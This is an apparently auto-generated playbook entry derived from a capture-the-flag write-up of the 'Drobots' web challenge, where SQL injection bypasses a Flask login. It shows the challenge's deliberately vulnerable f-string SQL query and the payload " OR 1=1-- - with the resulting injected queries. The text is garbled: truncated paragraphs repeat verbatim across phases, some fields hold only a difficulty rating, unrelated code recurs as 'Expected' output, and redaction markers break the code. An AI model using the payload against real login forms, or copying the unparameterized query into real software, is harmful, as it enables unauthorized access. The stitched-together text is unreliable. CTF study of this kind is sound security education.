# Drobots

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F0D565031A5142BC`
> Repository: siunam321/CTF-Writeups
> Original path: Cyber-Apocalypse-2023/Web/Drobots/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Cyber-Apocalypse-2023/Web/Drobots/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Cyber Apocalypse 2023
**Difficulty:** 

## Description

Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Drobots and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

python, docker

## Phases

### enumeration: Enumeration

Home page: In here, we see there's a login page. When I deal with a login page, I'll always try doing SQL injection to bypass the authentication. Some simple ' OR 1=1-- - may do the job: Ah Nope. Let's read the source code! In application/blueprints/routes.py, we see some interesting stuff: The /home route (endpoint) will return the flag. However, we need to be authenticated! In the /login route, we see it's using a fuction called login(), which is from application.database: And oh! There's a Py

```bash
┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Web/Drobots)-[2023.03.18|21:39:56(HKT)]
└> unzip web_drobots.zip
Archive:  web_drobots.zip
   creating: web_drobots/
   creating: web_drobots/config/
  inflating: web_drobots/config/supervisord.conf
  inflating: web_drobots/Dockerfile
  inflating: web_drobots/build-docker.sh
 extracting: web_drobots/flag.txt
   creating: web_drobots/challenge/
  inflating: web_drobots/challenge/run.py
   creating: web_drobots/challenge/application/
   creating: web_drobots/challenge/application/blueprints/
  inflating: web_drobots/challenge/application/blueprints/routes.py
  inflating: web_drobots/challenge/application/config.py
  inflating: web_drobots/challenge/application/util.py
  inflating: web_drobots/challenge/application/database.py
   creating: web_drobots/challenge/application/static/
   creating: web_drobots/challenge/application/static/css/
  inflating: web_drobots/challenge/application/static/css/bootstrap.min.css
  inflating: web_drobots/challenge/application/static/css/style.css
   creating: web_drobots/challenge/application/static/images/
  inflating: web_drobots/challenge/application/static/images/logo.png
   creating: web_drobots/challenge/application/static/js/
  inflating: web_drobots/challenge/application/static/js/script.js
  inflating: web_drobots/challenge/application/static/js/jquery.js
   creating: web_drobots/challenge/application/templates/
  inflating: web_drobots/challenge/application/templates/home.html
  inflating: web_drobots/challenge/application/templates/login.html
  inflating: web_drobots/challenge/application/main.py
  inflating: web_drobots/entrypoint.sh
```

**Expected:** from flask import Blueprint, render_template, request, session, redirect
from application.database import login
from application.util import response, isAuthenticated
[...]
flag = open('/flag.txt').read()
[...]
@web.route('/home')
@isAuthenticated
def home():
    return render_template('home.html', flag=flag)

### enumeration: Enumeration (command 2)

Home page: In here, we see there's a login page. When I deal with a login page, I'll always try doing SQL injection to bypass the authentication. Some simple ' OR 1=1-- - may do the job: Ah Nope. Let's read the source code! In application/blueprints/routes.py, we see some interesting stuff: The /home route (endpoint) will return the flag. However, we need to be authenticated! In the /login route, we see it's using a fuction called login(), which is from application.database: And oh! There's a Py

```py
@api.route('/login', methods=['POST'])
def apiLogin():
    if not request.is_json:
        return response('Invalid JSON!'), 400
    
    data = request.get_json()
    username = data.get('username', '')
    password = <REDACTED_SECRET>'password', '')
    
    if not username or not password:
        <REDACTED_SECRET> response('All fields are required!'), 401
    
    user = login(username, password)
    
    if user:
        session['auth'] = user
        return response('Success'), 200
        
    return response('Invalid credentials!'), 403
```

**Expected:** from flask import Blueprint, render_template, request, session, redirect
from application.database import login
from application.util import response, isAuthenticated
[...]
flag = open('/flag.txt').read()
[...]
@web.route('/home')
@isAuthenticated
def home():
    return render_template('home.html', flag=flag)

### enumeration: Enumeration (command 3)

Home page: In here, we see there's a login page. When I deal with a login page, I'll always try doing SQL injection to bypass the authentication. Some simple ' OR 1=1-- - may do the job: Ah Nope. Let's read the source code! In application/blueprints/routes.py, we see some interesting stuff: The /home route (endpoint) will return the flag. However, we need to be authenticated! In the /login route, we see it's using a fuction called login(), which is from application.database: And oh! There's a Py

```py
from colorama import Cursor
from application.util import createJWT
from flask_mysqldb import MySQL

mysql = MySQL()

def query_db(query, args=(), one=False):
    cursor = mysql.connection.cursor()
    cursor.execute(query, args)
    rv = [dict((cursor.description[idx][0], value)
        for idx, value in enumerate(row)) for row in cursor.fetchall()]
    return (rv[0] if rv else None) if one else rv

def login(username, password):
    # We should update our code base and use techniques like parameterization to avoid SQL Injection
    user = query_db(f'SELECT password FROM users WHERE username = "{username}" AND password = <REDACTED_SECRET>" ', one=True)

    if user:
        token = <REDACTED_SECRET>
        return token
    else:
        return False
```

**Expected:** from flask import Blueprint, render_template, request, session, redirect
from application.database import login
from application.util import response, isAuthenticated
[...]
flag = open('/flag.txt').read()
[...]
@web.route('/home')
@isAuthenticated
def home():
    return render_template('home.html', flag=flag)

### exploitation: Exploitation

That being said, we can bypass the authentication by using the following payload in the username field: The " is to escape the query string. So that the injected SQL query will become: Username: anything": Then, the OR 1=1 will always evaluate to True, which means we pass the check. Next, the -- - is to comment out the rest of the SQL query. Hence, the injected SQL query will become: However, instead of using OR 1=1, I wanna try something different: From Tib3rius tweet. That being said, if we kn

Documented artifact:
" OR 1=1-- -

### exploitation: Exploitation (command 2)

That being said, we can bypass the authentication by using the following payload in the username field: The " is to escape the query string. So that the injected SQL query will become: Username: anything": Then, the OR 1=1 will always evaluate to True, which means we pass the check. Next, the -- - is to comment out the rest of the SQL query. Hence, the injected SQL query will become: However, instead of using OR 1=1, I wanna try something different: From Tib3rius tweet. That being said, if we kn

Documented artifact:
SELECT password FROM users WHERE username = "anything"" AND password = <REDACTED_SECRET>"

### exploitation: Exploitation (command 3)

That being said, we can bypass the authentication by using the following payload in the username field: The " is to escape the query string. So that the injected SQL query will become: Username: anything": Then, the OR 1=1 will always evaluate to True, which means we pass the check. Next, the -- - is to comment out the rest of the SQL query. Hence, the injected SQL query will become: However, instead of using OR 1=1, I wanna try something different: From Tib3rius tweet. That being said, if we kn

Documented artifact:
SELECT password FROM users WHERE username = "" OR 1=1-- -" AND password = <REDACTED_SECRET>"

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Cyber-Apocalypse-2023/Web/Drobots/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Cyber-Apocalypse-2023/Web/Drobots/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
